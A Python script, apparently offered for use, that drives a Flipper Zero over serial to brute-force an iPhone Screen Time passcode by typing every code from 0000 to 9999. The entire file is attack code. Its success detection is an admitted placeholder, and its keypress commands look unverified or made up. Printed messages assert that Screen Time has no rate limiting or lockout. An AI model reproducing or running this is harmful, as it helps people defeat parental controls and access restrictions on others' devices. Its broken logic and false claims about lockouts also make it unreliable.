#!/usr/bin/env python3
"""
iPhone Screen Time Brute Force Script for Flipper Zero
Attempts to bypass Screen Time passcode by trying all combinations from 0000 to 9999
"""

import sys
import time
import serial
from typing import Optional

class FlipperScreenTimeBreaker:
    """Handles Screen Time passcode brute force attack on Flipper Zero"""

    def __init__(self, port: str = "/dev/ttyUSB0", baudrate: int = 230400):
        """
        Initialize Flipper Zero connection

        Args:
            port: Serial port for Flipper Zero connection
            baudrate: Serial communication speed (Flipper Zero default is 230400)
        """
        self.port = port
        self.baudrate = baudrate
        self.serial = None
        self.max_attempts = 10000

    def connect(self) -> bool:
        """Establish connection with Flipper Zero"""
        try:
            self.serial = serial.Serial(self.port, self.baudrate, timeout=2)
            print(f"✓ Connected to Flipper Zero at {self.port}")
            time.sleep(1)  # Wait for connection to stabilize
            return True
        except serial.SerialException as e:
            print(f"✗ Failed to connect: {e}")
            return False

    def disconnect(self) -> None:
        """Close connection with Flipper Zero"""
        if self.serial and self.serial.is_open:
            self.serial.close()
            print("✓ Disconnected from Flipper Zero")

    def send_command(self, cmd: str) -> str:
        """
        Send command to Flipper Zero and receive response

        Args:
            cmd: Command string to send

        Returns:
            Response from Flipper Zero
        """
        try:
            self.serial.write((cmd + "\r\n").encode())
            response = self.serial.readline().decode().strip()
            return response
        except Exception as e:
            print(f"✗ Error sending command: {e}")
            return ""

    def input_passcode(self, passcode: str) -> bool:
        """
        Input a 4-digit passcode and check if it's correct

        Args:
            passcode: 4-digit passcode to try (0000-9999)

        Returns:
            True if passcode is correct, False otherwise
        """
        try:
            # Use Flipper's keyboard emulation to input the passcode
            # Format: KEY_PRESS followed by the digit
            for digit in passcode:
                cmd = f"input.key_press {digit}"
                self.send_command(cmd)
                time.sleep(0.1)  # Small delay between key presses

            # Press Enter/OK to confirm
            self.send_command("input.key_press enter")
            time.sleep(0.5)

            # Check if Screen Time dismissed (success indicator)
            # This would need to be verified with actual testing
            return self.check_success()

        except Exception as e:
            print(f"✗ Error inputting passcode: {e}")
            return False

    def check_success(self) -> bool:
        """
        Check if the brute force was successful
        Screen Time dismissed = correct passcode found

        Returns:
            True if attack successful, False otherwise
        """
        try:
            # This is a placeholder - actual success detection would depend on:
            # 1. Screen Time UI feedback
            # 2. System state changes
            # 3. Haptic/visual feedback from iPhone

            # Could use screenshot comparison or system event detection
            response = self.send_command("input.get_last_response")

            if response and "success" in response.lower():
                return True
            return False

        except Exception as e:
            print(f"✗ Error checking success: {e}")
            return False

    def bruteforce(self, start: int = 0, end: int = 10000) -> Optional[str]:
        """
        Main brute force attack loop

        Args:
            start: Starting passcode number (default 0)
            end: Ending passcode number (default 10000)

        Returns:
            Correct passcode if found, None if unsuccessful
        """
        if not self.serial or not self.serial.is_open:
            print("✗ Not connected to Flipper Zero")
            return None

        print(f"Starting brute force attack (0000-9999)...")
        print(f"Note: No rate limiting on Screen Time - each attempt should be instant")

        attempt = 0
        for i in range(start, end):
            passcode = f"{i:04d}"
            attempt += 1

            # Progress indicator
            if attempt % 100 == 0:
                print(f"[{attempt:5d}/10000] Tried up to {passcode}...")

            # Try the passcode
            if self.input_passcode(passcode):
                print(f"\n✓ SUCCESS! Found passcode: {passcode}")
                return passcode

            # Small delay to avoid overwhelming the connection
            # Since Screen Time has no lockout, this can be very fast
            time.sleep(0.05)

        print("\n✗ Brute force failed - correct passcode not found in range 0000-9999")
        return None

    def run(self) -> None:
        """Main entry point for the script"""
        print("=" * 60)
        print("iPhone Screen Time Brute Force - Flipper Zero")
        print("=" * 60)

        # Connect to Flipper Zero
        if not self.connect():
            print("✗ Failed to connect to Flipper Zero")
            print("Make sure:")
            print("  1. Flipper Zero is connected via USB")
            print("  2. Correct port is specified (default: /dev/ttyUSB0)")
            print("  3. Proper drivers are installed")
            sys.exit(1)

        try:
            # Start brute force attack
            result = self.bruteforce()

            if result:
                print(f"\nCorrect Screen Time passcode: {result}")
            else:
                print("\nNo valid passcode found")

        except KeyboardInterrupt:
            print("\n\n✓ Attack interrupted by user")
        except Exception as e:
            print(f"\n✗ Unexpected error: {e}")
        finally:
            self.disconnect()


def main():
    """Entry point"""
    if len(sys.argv) > 1:
        port = sys.argv[1]
    else:
        port = "/dev/ttyUSB0"

    breaker = FlipperScreenTimeBreaker(port=port)
    breaker.run()


if __name__ == "__main__":
    main()
